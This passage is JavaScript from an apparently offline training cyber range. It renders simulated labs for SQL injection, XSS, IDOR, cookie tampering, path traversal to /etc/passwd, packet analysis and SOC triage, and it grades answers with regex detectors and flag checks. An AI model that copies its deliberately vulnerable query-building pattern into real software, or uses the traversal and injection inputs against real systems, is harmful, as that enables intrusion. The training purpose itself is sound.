    if (root) {
      var btns = root.querySelectorAll(".bs-lab-room-btn:not(.is-sandbox)");
      if (btns.length) {
        rooms = btns.length;
        done = root.querySelectorAll(".bs-lab-room-btn.is-done:not(.is-sandbox)").length;
      }
      var xpEl = root.querySelector(".bs-labs-badge.xp");
      if (xpEl) {
        var m = (xpEl.textContent || "").match(/(\d+)\s*\/\s*(\d+)/);
        if (m) { xp = parseInt(m[1], 10) || 0; maxXp = parseInt(m[2], 10) || maxXp; }
      }
    }
    return { rooms: rooms, done: done, xp: xp, maxXp: maxXp };
  }

  function trackStats(t) {
    if (t.external) return readLinuxStats();
    var xp = 0, maxXp = 0, done = 0;
    t.rooms.forEach(function (r) {
      maxXp += r.xp;
      if (state.verified[r.id]) { done++; xp += r.xp; }
    });
    return { rooms: t.rooms.length, done: done, xp: xp, maxXp: maxXp };
  }

  function totalStats() {
    var rooms = 0, done = 0, xp = 0, maxXp = 0;
    TRACKS.forEach(function (t) {
      var s = trackStats(t);
      rooms += s.rooms; done += s.done; xp += s.xp; maxXp += s.maxXp;
    });
    return { rooms: rooms, done: done, xp: xp, maxXp: maxXp };
  }

  function syncNavGap() {
    var hdr = document.getElementById("siteHeader") || document.querySelector("header.topbar");
    var gap = 96;
    if (hdr) {
      var pos = window.getComputedStyle(hdr).position;
      if (pos === "fixed" || pos === "absolute") {
        var navBottom = Math.ceil(hdr.getBoundingClientRect().bottom);
        var bodyPad = parseFloat(window.getComputedStyle(document.body).paddingTop) || 0;
        gap = Math.max(16, navBottom - bodyPad + 14);
      } else {
        gap = 16;
      }
    }
    if (hubEl) hubEl.style.paddingTop = gap + "px";
    if (viewEl) viewEl.style.paddingTop = gap + "px";
  }

  function ensureContainers() {
    if (!hubEl) {
      hubEl = document.createElement("div");
      hubEl.id = "bs-range-hub";
      document.body.appendChild(hubEl);
    }
    if (!viewEl) {
      viewEl = document.createElement("div");
      viewEl.id = "bs-range-view";
      document.body.appendChild(viewEl);
    }
    var labsRoot = document.getElementById("bs-labs-root");
    if (labsRoot && !labsRoot.querySelector(".bs-range-backbar")) {
      var bar = document.createElement("div");
      bar.className = "bs-range-backbar";
      bar.innerHTML =
        '<div class="bs-range-backleft">' +
          '<button type="button" class="bs-range-backbtn" data-go-hub="1">&larr; ALL TRACKS</button>' +
          '<span class="bs-range-crumb">TRACK: <b>LINUX &amp; RECON LABS</b></span>' +
        '</div>' +
        '<span class="bs-r-badge xp" id="bs-linux-range-xp"></span>';
      labsRoot.insertBefore(bar, labsRoot.firstChild);
      bar.addEventListener("click", function (e) {
        if (e.target.closest("[data-go-hub]")) showHub(true);
      });
    }
  }

  function updateLinuxBarXp() {
    var el = document.getElementById("bs-linux-range-xp");
    if (!el) return;
    var tot = totalStats();
    el.textContent = "TOTAL RANGE XP: " + tot.xp + " / " + tot.maxXp;
  }

  function showHub(pushHash) {
    ensureContainers();
    curTrack = null;
    curRoom = null;
    document.body.classList.add("bs-range-hub-open");
    document.body.classList.remove("bs-range-track-open");
    if (pushHash && location.hash !== "#hub") {
      try { history.replaceState(null, "", "#hub"); } catch (e) { location.hash = "#hub"; }
    }
    renderHub();
    syncNavGap();
    window.scrollTo(0, 0);
  }

  function openTrack(trackId, roomId, pushHash) {
    var t = getTrack(trackId);
    if (!t) { showHub(pushHash); return; }
    ensureContainers();
    if (t.external) {
      curTrack = t;
      curRoom = null;
      document.body.classList.remove("bs-range-hub-open");
      document.body.classList.remove("bs-range-track-open");
      if (pushHash) { try { history.replaceState(null, "", "#linux"); } catch (e) { location.hash = "#linux"; } }
      updateLinuxBarXp();
      window.dispatchEvent(new Event("resize"));
      window.scrollTo(0, 0);
      return;
    }
    curTrack = t;
    curRoom = (roomId && t.rooms.filter(function (r) { return r.id === roomId; })[0]) || t.rooms[0];
    uiTemp = {};
    document.body.classList.remove("bs-range-hub-open");
    document.body.classList.add("bs-range-track-open");
    if (pushHash) { try { history.replaceState(null, "", "#" + t.id); } catch (e) { location.hash = "#" + t.id; } }
    renderTrack();
    syncNavGap();
    window.scrollTo(0, 0);
  }

  function renderHub() {
    var tot = totalStats();
    var pct = tot.rooms ? Math.round((tot.done / tot.rooms) * 100) : 0;
    var cards = TRACKS.map(function (t) {
      var s = trackStats(t);
      var tp = s.rooms ? Math.round((s.done / s.rooms) * 100) : 0;
      var rmLabel = t.external ? (s.rooms + " LABS + SANDBOX") : (s.rooms + " ROOMS");
      return '<button type="button" class="bs-rh-card is-' + esc(t.id) + '" data-open-track="' + esc(t.id) + '">' +
        '<div class="bs-rh-ctop">' +
          '<span class="bs-rh-tag">' + esc(t.tag) + '</span>' +
          '<span class="bs-r-badge ' + (t.diff.indexOf("HARD") >= 0 ? "hard" : (t.diff.indexOf("MED") >= 0 ? "med" : "easy")) + '">' + esc(t.diff) + '</span>' +
        '</div>' +
        '<div class="bs-rh-ctitle">' + esc(t.title) + '</div>' +
        '<div class="bs-rh-cdesc">' + esc(t.desc) + '</div>' +
        '<div class="bs-rh-cfoot">' +
          '<div class="bs-rh-meta"><span>' + rmLabel + ' &middot; ' + s.done + '/' + s.rooms + ' DONE</span><span>' + s.xp + ' / ' + s.maxXp + ' XP</span></div>' +
          '<div class="bs-rh-pbar"><div class="bs-rh-pfill" style="width:' + tp + '%"></div></div>' +
          '<span class="bs-rh-open">' + (t.external ? "LAUNCH TERMINAL TRACK &rarr;" : "OPEN TRACK &rarr;") + '</span>' +
        '</div>' +
      '</button>';
    }).join("");

    hubEl.innerHTML =
      '<div class="bs-rh-hero">' +
        '<div>' +
          '<h1 class="bs-rh-h1">BLACK<b>STROKE</b> // CYBER RANGE HUB</h1>' +
          '<p class="bs-rh-sub">9 hands-on offline tracks &middot; ' + tot.rooms + ' graded rooms + Free Sandbox &middot; Flags unlock only when every room objective is solved.</p>' +
        '</div>' +
        '<div class="bs-rh-stats">' +
          '<span class="bs-r-badge cyan">PROGRESS: ' + tot.done + ' / ' + tot.rooms + ' (' + pct + '%)</span>' +
          '<span class="bs-r-badge xp">RANGE XP: ' + tot.xp + ' / ' + tot.maxXp + '</span>' +
        '</div>' +
      '</div>' +
      '<div class="bs-rh-grid">' + cards + '</div>';

    var btns = hubEl.querySelectorAll("[data-open-track]");
    for (var i = 0; i < btns.length; i++) {
      btns[i].addEventListener("click", function () {
        openTrack(this.getAttribute("data-open-track"), null, true);
      });
    }
  }

  function markSolved(room, msg) {
    state.solved[room.id] = true;
    saveState();
    uiTemp.status = msg || ("SOLVED! Flag unlocked: " + room.flag);
    uiTemp.statusCls = "ok";
    renderTrack();
  }

  function renderTrack() {
    var t = curTrack;
    var r = curRoom;
    var s = trackStats(t);
    var tot = totalStats();
    var solved = Boolean(state.solved[r.id]);
    var verified = Boolean(state.verified[r.id]);

    var roomBtns = t.rooms.map(function (rm) {
      var done = Boolean(state.verified[rm.id]);
      return '<button type="button" class="bs-rv-rbtn' + (rm.id === r.id ? " is-active" : "") + (done ? " is-done" : "") + '" data-room="' + esc(rm.id) + '">' +
        (done ? "&#10003; " : "") + esc(rm.short) + '</button>';
    }).join("");

    var unlockHtml = solved
      ? '<div class="bs-rv-unlock">&#9733; OBJECTIVE COMPLETE &mdash; FLAG UNLOCKED: ' + esc(r.flag) + '</div>'
      : '';

    var flagControls = verified
      ? '<div class="bs-rv-status ok">&#10003; FLAG VERIFIED (+' + r.xp + ' XP)</div>'
      : '<div class="bs-rv-row">' +
          '<input type="text" class="bs-rv-in" id="bs-rv-flag-in" style="flex:1" placeholder="' + (solved ? "Paste BS{...}" : "LOCKED — solve room first") + '" ' + (solved ? "" : "disabled") + ' />' +
          '<button type="button" class="bs-rv-btn primary" id="bs-rv-flag-btn" ' + (solved ? "" : "disabled") + '>' + (solved ? "VERIFY" : "LOCKED") + '</button>' +
        '</div>' +
        '<div class="bs-rv-status ' + esc(uiTemp.flagCls || "") + '" id="bs-rv-flag-msg">' + esc(uiTemp.flagMsg || (solved ? "Copy the unlocked flag and verify it." : "Solve the interactive lab on the right to unlock.")) + '</div>';

    viewEl.innerHTML =
      '<div class="bs-range-backbar">' +
        '<div class="bs-range-backleft">' +
          '<button type="button" class="bs-range-backbtn" id="bs-rv-back">&larr; ALL TRACKS</button>' +
          '<span class="bs-range-crumb">TRACK: <b>' + esc(t.title.toUpperCase()) + '</b></span>' +
          '<span class="bs-r-badge ' + (r.diff === "HARD" ? "hard" : (r.diff === "MED" ? "med" : "easy")) + '">' + esc(r.diff) + ' &middot; ' + r.xp + ' XP</span>' +
        '</div>' +
        '<div class="bs-rv-row">' +
          '<span class="bs-r-badge xp">TRACK: ' + s.done + '/' + s.rooms + ' (' + s.xp + ' XP)</span>' +
          '<span class="bs-r-badge cyan">RANGE XP: ' + tot.xp + '/' + tot.maxXp + '</span>' +
          '<button type="button" class="bs-rv-btn" id="bs-rv-reset">RESET ROOM</button>' +
        '</div>' +
      '</div>' +
      '<div class="bs-rv-rooms">' + roomBtns + '</div>' +
      '<div class="bs-rv-grid">' +
        '<div class="bs-rv-panel">' +
          '<div class="bs-rv-sec">MISSION BRIEF</div>' +
          '<h2 class="bs-rv-title">' + esc(r.title) + '</h2>' +
          '<p class="bs-rv-desc">' + esc(r.desc) + '</p>' +
          '<div class="bs-rv-task' + (solved ? " is-done" : "") + '">' +
            '<strong>' + (solved ? "&#10003; COMPLETE" : "OBJECTIVE") + '</strong><br/>' +
            esc(r.tasks ? r.tasks.join(" / ") : "Inspect the artifact, solve the prompt, and verify your flag.") +
          '</div>' +
          '<div class="bs-rv-row"><button type="button" class="bs-rv-btn" id="bs-rv-hint-btn">' + (uiTemp.showHint ? "HIDE HINT" : "SHOW HINT") + '</button></div>' +
          (uiTemp.showHint ? '<div class="bs-rv-hint">' + esc(r.hint) + '</div>' : "") +
          unlockHtml +
          '<div class="bs-rv-sec" style="margin-top:6px;">SUBMIT FLAG</div>' +
          flagControls +
        '</div>' +
        '<div class="bs-rv-stage" id="bs-rv-stage"></div>' +
      '</div>';

    document.getElementById("bs-rv-back").addEventListener("click", function () { showHub(true); });
    document.getElementById("bs-rv-hint-btn").addEventListener("click", function () { uiTemp.showHint = !uiTemp.showHint; renderTrack(); });
    document.getElementById("bs-rv-reset").addEventListener("click", function () {
      delete state.solved[r.id];
      delete state.progress[r.id];
      uiTemp = {};
      saveState();
      renderTrack();
    });

    var rbs = viewEl.querySelectorAll("[data-room]");
    for (var i = 0; i < rbs.length; i++) {
      rbs[i].addEventListener("click", function () {
        openTrack(t.id, this.getAttribute("data-room"), true);
      });
    }

    var fb = document.getElementById("bs-rv-flag-btn");
    var fi = document.getElementById("bs-rv-flag-in");
    if (fb && fi) {
      var submitFlag = function () {
        if (!state.solved[r.id]) return;
        var val = (fi.value || "").trim();
        if (val === r.flag) {
          state.verified[r.id] = true;
          saveState();
          uiTemp.flagMsg = "FLAG ACCEPTED! +" + r.xp + " XP";
          uiTemp.flagCls = "ok";
          renderTrack();
        } else {
          uiTemp.flagMsg = "Wrong flag — copy the unlocked BS{...} string exactly.";
          uiTemp.flagCls = "err";
          var fm = document.getElementById("bs-rv-flag-msg");
          if (fm) { fm.textContent = uiTemp.flagMsg; fm.className = "bs-rv-status err"; }
        }
      };
      fb.addEventListener("click", submitFlag);
      fi.addEventListener("keydown", function (e) { if (e.key === "Enter") submitFlag(); });
    }

    var stage = document.getElementById("bs-rv-stage");
    if (t.id === "web") renderWeb(stage, r);
    else if (t.id === "pcap") renderPcap(stage, r);
    else if (t.id === "soc") renderSoc(stage, r);
    else if (t.id === "osint") renderOsint(stage, r);
    else if (t.id === "rev") renderRev(stage, r);
    else if (t.id === "ad") renderAd(stage, r);
    else if (t.id === "cloud") renderCloud(stage, r);
    else if (t.id === "audit") renderAudit(stage, r);
  }

  /* ---- TRACK 2: WEB EXPLOITATION ---- */
  function renderWeb(stage, r) {
    if (r.mode === "sqli") {
      var u = uiTemp.u != null ? uiTemp.u : "admin";
      var p = uiTemp.p != null ? uiTemp.p : "";
      stage.innerHTML =
        '<div class="bs-wb-bar"><span class="bs-wb-dot r"></span><span class="bs-wb-dot y"></span><span class="bs-wb-dot g"></span><input class="bs-rv-in" style="flex:1" readonly value="http://portal.bs/login" /></div>' +
        '<div class="bs-rv-box">' +
          '<div class="bs-rv-sec">LEGACY ADMIN LOGIN</div>' +
          '<div class="bs-rv-row"><input id="wb-u" class="bs-rv-in" style="flex:1" value="' + esc(u) + '" placeholder="Username" /><input id="wb-p" class="bs-rv-in" style="flex:1" type="password" value="' + esc(p) + '" placeholder="Password" /><button id="wb-go" class="bs-rv-btn primary">LOGIN</button></div>' +
          '<div class="bs-rv-sec">LIVE SQL QUERY EXECUTED ON SERVER</div>' +
          '<pre class="bs-rv-pre" id="wb-sql"></pre>' +
        '</div>' +
        '<pre class="bs-rv-pre">' + esc(uiTemp.resp || "HTTP/1.1 — Submit credentials to inspect server response.") + '</pre>';
      var uEl = document.getElementById("wb-u"), pEl = document.getElementById("wb-p"), sqlEl = document.getElementById("wb-sql");
      var updSql = function () { sqlEl.textContent = "SELECT * FROM users WHERE user='" + uEl.value + "' AND pass='" + pEl.value + "';"; };
      updSql();
      uEl.addEventListener("input", updSql); pEl.addEventListener("input", updSql);
      document.getElementById("wb-go").addEventListener("click", function () {
        uiTemp.u = uEl.value; uiTemp.p = pEl.value;
        var sqliRx = /('|"|\badmin\b).*?\b(or|union)\b.*?(--|#|\/\*|1\s*=\s*1|'1'='1'|"1"="1"|true)|^\s*admin'\s*(--|#)/i;
        if (sqliRx.test(uEl.value)) {
          uiTemp.resp = "HTTP/1.1 200 OK\nLogged in as: administrator (bypassed WHERE clause!)\nSet-Cookie: role=admin";
          markSolved(r);
        } else {
          uiTemp.resp = "HTTP/1.1 401 Unauthorized\nInvalid username or password.";
          renderTrack();
        }
      });
    } else if (r.mode === "xss") {
      var q = uiTemp.q || "";
      stage.innerHTML =
        '<div class="bs-wb-bar"><span class="bs-wb-dot r"></span><span class="bs-wb-dot y"></span><span class="bs-wb-dot g"></span><input class="bs-rv-in" style="flex:1" readonly value="http://search.bs/?q=' + esc(q) + '" /></div>' +
        '<div class="bs-rv-box">' +
          '<div class="bs-rv-sec">SITE SEARCH (UNESCAPED REFLECTION — SANDBOXED)</div>' +
          '<div class="bs-rv-row"><input id="wb-q" class="bs-rv-in" style="flex:1" value="' + esc(q) + '" placeholder="Search term or XSS payload..." /><button id="wb-go" class="bs-rv-btn primary">SEARCH</button></div>' +
        '</div>' +
        '<div class="bs-rv-sec">RAW HTTP HTML RESPONSE BODY</div>' +
        '<pre class="bs-rv-pre">&lt;div class="results"&gt;\n  Showing results for: ' + esc(q || "(empty)") + '\n&lt;/div&gt;</pre>' +
        '<div class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "No script execution detected yet.") + '</div>';
      document.getElementById("wb-go").addEventListener("click", function () {
        var val = document.getElementById("wb-q").value;
        uiTemp.q = val;
        var xssRx = /<\s*script\b[^>]*>[\s\S]*?(alert|prompt|confirm)|<\s*(img|svg|body|iframe)\b[^>]*\bon\w+\s*=|javascript\s*:/i;
        if (xssRx.test(val)) {
          markSolved(r, "SANDBOX ALERT: XSS payload executed safely inside simulator!");
        } else {
          uiTemp.status = "Rendered plain text only — no executable JS sink triggered.";
          uiTemp.statusCls = "err";
          renderTrack();
        }
      });
    } else if (r.mode === "idor") {
      var url = uiTemp.url || "http://hr.bs/profile?id=1001";
      var profiles = {
        "1000": "ID: 1000 | User: it_admin | Role: SUPERADMIN | Note: Legacy first account provisioned before staff IDs.",
        "1001": "ID: 1001 | User: agent_ali | Role: INTERN | Note: Your own profile. Try inspecting adjacent numeric IDs.",
        "1002": "ID: 1002 | User: sara_dev | Role: DEVELOPER | Note: No sensitive data.",
        "1003": "ID: 1003 | User: bilal_qa | Role: QA | Note: Reports bugs to IT admin (ID 1000)."
      };
      stage.innerHTML =
        '<div class="bs-wb-bar"><span class="bs-wb-dot r"></span><span class="bs-wb-dot y"></span><span class="bs-wb-dot g"></span><input id="wb-url" class="bs-rv-in" style="flex:1" value="' + esc(url) + '" /><button id="wb-go" class="bs-rv-btn primary">GO</button></div>' +
        '<div class="bs-rv-row"><button class="bs-rv-btn" data-seturl="http://hr.bs/profile?id=1001">?id=1001</button><button class="bs-rv-btn" data-seturl="http://hr.bs/profile?id=1002">?id=1002</button><button class="bs-rv-btn" data-seturl="http://hr.bs/profile?id=1003">?id=1003</button></div>' +
        '<pre class="bs-rv-pre">' + esc(uiTemp.resp || profiles["1001"]) + '</pre>';
      var goIdor = function (uVal) {
        uiTemp.url = uVal;
        var m = uVal.match(/[?&]id=(\d+)/);
        var id = m ? m[1] : "";
        if (profiles[id]) {
          uiTemp.resp = "HTTP/1.1 200 OK\n" + profiles[id];
          if (id === "1000") { markSolved(r); return; }
        } else {
          uiTemp.resp = "HTTP/1.1 404 Not Found\nNo employee record for id=" + (id || "(missing)");
        }
        renderTrack();
      };
      document.getElementById("wb-go").addEventListener("click", function () { goIdor(document.getElementById("wb-url").value); });
      var setBtns = stage.querySelectorAll("[data-seturl]");
      for (var i = 0; i < setBtns.length; i++) setBtns[i].addEventListener("click", function () { goIdor(this.getAttribute("data-seturl")); });
    } else if (r.mode === "cookie") {
      var role = uiTemp.role || "guest";
      stage.innerHTML =
        '<div class="bs-wb-bar"><span class="bs-wb-dot r"></span><span class="bs-wb-dot y"></span><span class="bs-wb-dot g"></span><input class="bs-rv-in" style="flex:1" readonly value="http://panel.bs/dashboard" /></div>' +
        '<div class="bs-rv-box">' +
          '<div class="bs-rv-sec">COOKIE INSPECTOR (CLIENT-SIDE)</div>' +
          '<div class="bs-rv-row"><span style="font-size:0.65rem;">session=bs_8821;</span><span style="font-size:0.65rem;color:#f5c542;">role=</span><input id="wb-role" class="bs-rv-in" style="width:140px;" value="' + esc(role) + '" /><button id="wb-go" class="bs-rv-btn primary">SEND REQUEST</button></div>' +
        '</div>' +
        '<pre class="bs-rv-pre">' + esc(uiTemp.resp || "GET /dashboard\nCookie: session=bs_8821; role=guest\n\n403 Forbidden — Admin role required.") + '</pre>';
      document.getElementById("wb-go").addEventListener("click", function () {
        var val = (document.getElementById("wb-role").value || "").trim().toLowerCase();
        uiTemp.role = val;
        if (val === "admin") {
          uiTemp.resp = "GET /dashboard\nCookie: session=bs_8821; role=admin\n\n200 OK — Welcome to Admin Control Panel!";
          markSolved(r);
        } else {
          uiTemp.resp = "GET /dashboard\nCookie: session=bs_8821; role=" + val + "\n\n403 Forbidden — Admin role required.";
          renderTrack();
        }
      });
    } else if (r.mode === "traversal") {
      var st = state.progress[r.id] || { rob: false, etc: false };
      var tUrl = uiTemp.url || "http://files.bs/";
      stage.innerHTML =
        '<div class="bs-wb-bar"><span class="bs-wb-dot r"></span><span class="bs-wb-dot y"></span><span class="bs-wb-dot g"></span><input id="wb-url" class="bs-rv-in" style="flex:1" value="' + esc(tUrl) + '" /><button id="wb-go" class="bs-rv-btn primary">GO</button></div>' +
        '<div class="bs-rv-row"><span class="bs-r-badge ' + (st.rob ? "easy" : "") + '">' + (st.rob ? "&#10003; robots.txt read" : "1. Check /robots.txt") + '</span><span class="bs-r-badge ' + (st.etc ? "easy" : "") + '">' + (st.etc ? "&#10003; /etc/passwd read" : "2. Read ../../etc/passwd") + '</span></div>' +
        '<pre class="bs-rv-pre">' + esc(uiTemp.resp || "Welcome to BS File Server.\nTry /download?file=welcome.txt or inspect crawler rules.") + '</pre>';
      var goTrav = function () {
        var val = (document.getElementById("wb-url").value || "").trim();
        uiTemp.url = val;
        if (/robots\.txt/i.test(val)) {
          st.rob = true;
          uiTemp.resp = "User-agent: *\nDisallow: /backup/\n# Dev note: /download?file=welcome.txt lacks path sanitization";
        } else if (/(\.\.\/|%2e%2e)/i.test(val) && /etc\/passwd/i.test(val)) {
          st.etc = true;
          uiTemp.resp = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nagent:x:1000:1000::/home/agent:/bin/bash";
        } else if (/welcome\.txt/i.test(val)) {
          uiTemp.resp = "BS File Server v1.2 — public download test file.";
        } else {
          uiTemp.resp = "HTTP/1.1 404 Not Found — try /robots.txt or /download?file=welcome.txt";
        }
        state.progress[r.id] = st;
        saveState();
        if (st.rob && st.etc) { markSolved(r); return; }
        renderTrack();
      };
      document.getElementById("wb-go").addEventListener("click", goTrav);
    }
  }

  /* ---- TRACK 3: NETWORK & PCAP ---- */
  function renderPcap(stage, r) {
    var filt = uiTemp.filt || "ALL";
    var selId = uiTemp.selId || r.packets[0].id;
    var filtered = r.packets.filter(function (p) { return filt === "ALL" || p.proto === filt; });
    var sel = r.packets.filter(function (p) { return p.id === selId; })[0] || filtered[0] || r.packets[0];
    var protos = ["ALL", "HTTP", "DNS", "TCP", "ICMP"];
    var fBtns = protos.map(function (pr) {
      return '<button type="button" class="bs-rv-btn' + (filt === pr ? " is-active" : "") + '" data-pf="' + pr + '">' + pr + '</button>';
    }).join("");
    var rows = filtered.map(function (p) {
      return '<tr class="is-click' + (p.id === sel.id ? " is-sel" : "") + (p.flagRow ? " is-flag" : "") + '" data-pid="' + p.id + '">' +
        '<td>' + p.id + '</td><td>' + esc(p.time) + '</td><td>' + esc(p.src) + '</td><td>' + esc(p.dst) + '</td><td>' + esc(p.proto) + '</td><td>' + p.len + '</td><td>' + esc(p.info) + '</td></tr>';
    }).join("");

    var hexBox = r.hexHelper
      ? '<div class="bs-rv-box"><div class="bs-rv-sec">HEX &rarr; ASCII DECODER</div><div class="bs-rv-row"><input id="pc-hex" class="bs-rv-in" style="flex:1" value="' + esc(uiTemp.hexIn || "") + '" placeholder="Paste hex chunks e.g. 4b45593a..." /><button id="pc-dec" class="bs-rv-btn">DECODE HEX</button></div><div class="bs-rv-status ok">' + esc(uiTemp.hexOut || "") + '</div></div>'
      : '';

    var qs = r.questions.map(function (q, qi) {
      return '<div class="bs-rv-row"><span style="font-size:0.63rem;min-width:210px;">' + esc(q.label) + '</span><input class="bs-rv-in" style="flex:1" data-qk="' + qi + '" value="' + esc(uiTemp["q" + qi] || "") + '" placeholder="' + esc(q.placeholder) + '" /></div>';
    }).join("");

    stage.innerHTML =
      '<div class="bs-rv-row"><span class="bs-rv-sec">PROTOCOL FILTER:</span>' + fBtns + '</div>' +
      '<div class="bs-rv-tblwrap"><table class="bs-rv-tbl"><thead><tr><th>#</th><th>TIME</th><th>SRC</th><th>DST</th><th>PROTO</th><th>LEN</th><th>INFO</th></tr></thead><tbody>' + rows + '</tbody></table></div>' +
      '<div class="bs-rv-sec">PACKET #' + sel.id + ' INSPECTOR</div>' +
      '<pre class="bs-rv-pre">' + esc(sel.detail) + '</pre>' +
      hexBox +
      '<div class="bs-rv-box"><div class="bs-rv-sec">SUBMIT ANALYSIS</div>' + qs +
        '<div class="bs-rv-row"><button id="pc-sub" class="bs-rv-btn primary">CHECK ANSWER</button><span class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</span></div>' +
      '</div>';

    var fbs = stage.querySelectorAll("[data-pf]");
    for (var i = 0; i < fbs.length; i++) fbs[i].addEventListener("click", function () { uiTemp.filt = this.getAttribute("data-pf"); renderTrack(); });
    var rws = stage.querySelectorAll("[data-pid]");
    for (var j = 0; j < rws.length; j++) rws[j].addEventListener("click", function () { uiTemp.selId = parseInt(this.getAttribute("data-pid"), 10); renderTrack(); });
    if (r.hexHelper) {
      document.getElementById("pc-dec").addEventListener("click", function () {
        var h = document.getElementById("pc-hex").value;
        uiTemp.hexIn = h;
        uiTemp.hexOut = "ASCII: " + hexToAscii(h);
        renderTrack();
      });
    }
    document.getElementById("pc-sub").addEventListener("click", function () {
      var okAll = true;
      r.questions.forEach(function (q, qi) {
        var el = stage.querySelector('[data-qk="' + qi + '"]');
        var v = (el ? el.value : "").trim().toLowerCase();
        uiTemp["q" + qi] = el ? el.value : "";
        if (q.answer.indexOf(v) < 0) okAll = false;
      });
      if (okAll) markSolved(r);
      else { uiTemp.status = "Not quite — inspect the highlighted packet(s) and try again."; uiTemp.statusCls = "err"; renderTrack(); }
    });
  }

  /* ---- TRACK 4: SOC / SIEM ---- */
  function renderSoc(stage, r) {
    var q = (uiTemp.sq || "").toLowerCase();
    var evs = r.events.filter(function (ln) { return !q || ln.toLowerCase().indexOf(q) >= 0; });
    var decBox = r.b64Payload
      ? '<div class="bs-rv-row"><button id="soc-dec" class="bs-rv-btn">DECODE -EncodedCommand (SAFE)</button></div>' + (uiTemp.dec ? '<pre class="bs-rv-pre" style="color:#fde68a;">DECODED: ' + esc(r.b64Decoded) + '</pre>' : '')
      : '';
    var verd = uiTemp.verd || "";

    stage.innerHTML =
      '<div class="bs-rv-row"><span class="bs-rv-sec">SIEM QUERY:</span><input id="soc-q" class="bs-rv-in" style="flex:1" value="' + esc(uiTemp.sq || "") + '" placeholder="Filter logs (e.g. ACCEPTED, spf, CHG)..." /><button id="soc-fbtn" class="bs-rv-btn">FILTER</button></div>' +
      '<pre class="bs-rv-pre">' + esc(evs.length ? evs.join("\n") : "(no matching events)") + '</pre>' +
      decBox +
      '<div class="bs-rv-box">' +
        '<div class="bs-rv-sec">TRIAGE VERDICT &amp; KEY IOC</div>' +
        '<div class="bs-rv-row">' +
          '<button type="button" class="bs-rv-btn' + (verd === "TP" ? " warn" : "") + '" id="soc-tp">TRUE POSITIVE</button>' +
          '<button type="button" class="bs-rv-btn' + (verd === "FP" ? " ok" : "") + '" id="soc-fp">FALSE POSITIVE</button>' +
        '</div>' +
        '<div class="bs-rv-row"><span style="font-size:0.63rem;">' + esc(r.iocLabel) + '</span><input id="soc-ioc" class="bs-rv-in" style="flex:1" value="' + esc(uiTemp.ioc || "") + '" placeholder="' + esc(r.iocPh) + '" /><button id="soc-sub" class="bs-rv-btn primary">CLOSE ALERT</button></div>' +
        '<div class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</div>' +
      '</div>';

    document.getElementById("soc-fbtn").addEventListener("click", function () { uiTemp.sq = document.getElementById("soc-q").value; uiTemp.ioc = document.getElementById("soc-ioc").value; renderTrack(); });
    if (r.b64Payload) document.getElementById("soc-dec").addEventListener("click", function () { uiTemp.dec = true; renderTrack(); });
    document.getElementById("soc-tp").addEventListener("click", function () { uiTemp.verd = "TP"; uiTemp.ioc = document.getElementById("soc-ioc").value; renderTrack(); });
    document.getElementById("soc-fp").addEventListener("click", function () { uiTemp.verd = "FP"; uiTemp.ioc = document.getElementById("soc-ioc").value; renderTrack(); });
    document.getElementById("soc-sub").addEventListener("click", function () {
      var v = (document.getElementById("soc-ioc").value || "").trim().toLowerCase();
      uiTemp.ioc = document.getElementById("soc-ioc").value;
      if (uiTemp.verd === r.verdict && r.iocAns.indexOf(v) >= 0) markSolved(r);
      else { uiTemp.status = "Check both verdict (TP/FP) and the exact IOC/ticket value."; uiTemp.statusCls = "err"; renderTrack(); }
    });
  }

  /* ---- TRACK 5: OSINT & FORENSICS ---- */
  function renderOsint(stage, r) {
    if (r.mode === "evidence") {
      var tabIdx = uiTemp.tabIdx || 0;
      var tBtns = r.tabs.map(function (tb, i) {
        return '<button type="button" class="bs-rv-btn' + (i === tabIdx ? " is-active" : "") + '" data-ti="' + i + '">' + esc(tb.name) + '</button>';
      }).join("");
      var qs = r.questions.map(function (q, qi) {
        return '<div class="bs-rv-row"><span style="font-size:0.63rem;min-width:210px;">' + esc(q.label) + '</span><input class="bs-rv-in" style="flex:1" data-oq="' + qi + '" value="' + esc(uiTemp["oq" + qi] || "") + '" placeholder="' + esc(q.placeholder) + '" /></div>';
      }).join("");
      stage.innerHTML =
        '<div class="bs-rv-tabs">' + tBtns + '</div>' +
        '<pre class="bs-rv-pre">' + esc(r.tabs[tabIdx].body) + '</pre>' +
        '<div class="bs-rv-box"><div class="bs-rv-sec">CORRELATE FINDINGS</div>' + qs +
          '<div class="bs-rv-row"><button id="os-sub" class="bs-rv-btn primary">VERIFY FINDINGS</button><span class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</span></div>' +
        '</div>';
      var tbs = stage.querySelectorAll("[data-ti]");
      for (var i = 0; i < tbs.length; i++) tbs[i].addEventListener("click", function () { uiTemp.tabIdx = parseInt(this.getAttribute("data-ti"), 10); renderTrack(); });
      document.getElementById("os-sub").addEventListener("click", function () {
        var okAll = true;
        r.questions.forEach(function (q, qi) {
          var el = stage.querySelector('[data-oq="' + qi + '"]');
          uiTemp["oq" + qi] = el ? el.value : "";
          var v = (el ? el.value : "").trim().toLowerCase();
          if (q.answer.indexOf(v) < 0) okAll = false;
        });
        if (okAll) markSolved(r);
        else { uiTemp.status = "One or more answers do not match the evidence tabs."; uiTemp.statusCls = "err"; renderTrack(); }
      });
    } else if (r.mode === "timeline") {
      var picks = uiTemp.picks || [];
      var cards = r.items.map(function (it) {
        var pos = picks.indexOf(it.id);
        return '<button type="button" class="bs-tl-card' + (pos >= 0 ? " is-picked" : "") + '" data-tli="' + it.id + '">' +
          '<strong>' + (pos >= 0 ? "#" + (pos + 1) + " " : "") + '[' + it.id + ']</strong> ' + esc(it.text) + '</button>';
      }).join("");
      stage.innerHTML =
        '<div class="bs-rv-sec">CLICK ARTIFACTS IN CHRONOLOGICAL ORDER (EARLIEST &rarr; LATEST)</div>' +
        cards +
        '<div class="bs-rv-row"><span class="bs-r-badge cyan">ORDER: ' + (picks.length ? picks.join(" -> ") : "(none)") + '</span><button id="tl-clr" class="bs-rv-btn">CLEAR</button><button id="tl-chk" class="bs-rv-btn primary">VERIFY ORDER</button></div>' +
        '<div class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</div>';
      var cs = stage.querySelectorAll("[data-tli]");
